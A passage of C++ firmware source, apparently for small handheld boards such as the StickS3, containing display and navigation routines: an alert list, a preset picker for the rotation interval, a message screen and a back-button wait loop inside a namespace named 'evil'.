        { int cap = lay::fit(22, d.width() / 6); if ((int)s.length() > cap) s = s.substring(0, cap - 2) + ".."; }
        d.text(lay::px(d, 5), y, ("  " + s).c_str()); y += lh;
        char b[16]; snprintf(b, sizeof b, "  %lums", ciw::s_alerts[idx].durationMs); d.text(lay::px(d, 5), y, b); y += lh;
      }
      if (ciw::s_alertCount > shown) { char b[16]; snprintf(b, sizeof b, "...%d more", ciw::s_alertCount - shown); d.text(lay::px(d, 5), y, b); }
    }
    d.flush();
    waitBack(ctx);
  }

  void setRotation(Context& ctx) {
    // Cat.3 (no-keyboard): rotation interval chosen from a nav PRESET LIST instead of typed
    // digits, so the 2-button StickS3 (no keyboard) and every board can set it at the nav floor.
    Display& d = ctx.display;
    static const int PRESETS[] = {5, 10, 30, 60, 120, 300};
    const int N = (int)(sizeof(PRESETS) / sizeof(PRESETS[0]));
    int sel = 1;  // default 10s
    { unsigned long cur = rotationMs_ / 1000; for (int i = 0; i < N; i++) if ((unsigned long)PRESETS[i] == cur) { sel = i; break; } }
    for (;;) {
      int lh = d.fontHeight() + lay::px(d, 2), y = lay::px(d, 2);
      d.clear(theme().menuBg);
      d.setText(color::Cyan, theme().menuBg, lay::title(d)); d.text(lay::px(d, 5), y, "Rotation (sec)"); y += lh + lay::px(d, 2);
      for (int i = 0; i < N; i++) {
        bool s = (i == sel);
        if (s) { d.fillRect(0, y, d.width(), lh, theme().menuSelBg); d.setText(theme().menuTextFocus, theme().menuSelBg, lay::title(d)); }
        else   { d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d)); }
        char b[16]; snprintf(b, sizeof b, "%s%ds", s ? "> " : "  ", PRESETS[i]);
        d.text(lay::px(d, 5), y, b); y += lh;
      }
      d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d)); d.text(lay::px(d, 5), d.height() - lay::px(d, 12), "^v  OK  BACK");
      d.flush();
      for (;;) {
        Nav n; char c; poll(n, c); (void)c;
        if (n == Nav::BACK) return;
        if (n == Nav::UP)   { sel = (sel - 1 + N) % N; break; }
        if (n == Nav::DOWN) { sel = (sel + 1) % N; break; }   // wrap: StickS3's single DOWN reaches every preset
        if (n == Nav::SELECT) { rotationMs_ = (unsigned long)PRESETS[sel] * 1000UL; return; }
        delay(10);
      }
    }
  }

  void msg(Context& ctx, const char* text) {
    Display& d = ctx.display;
    d.clear(theme().menuBg);
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));
    d.text(lay::px(d, 5), d.height() / 2 - lay::px(d, 8), text);
    d.flush();
    delay(1200);
  }

  void waitBack(Context& ctx) {
    (void)ctx;
    for (;;) {
      Nav n; char c; poll(n, c);
      if (n == Nav::BACK || n == Nav::SELECT) return;
      delay(10);
    }
  }
};

}  // namespace evil
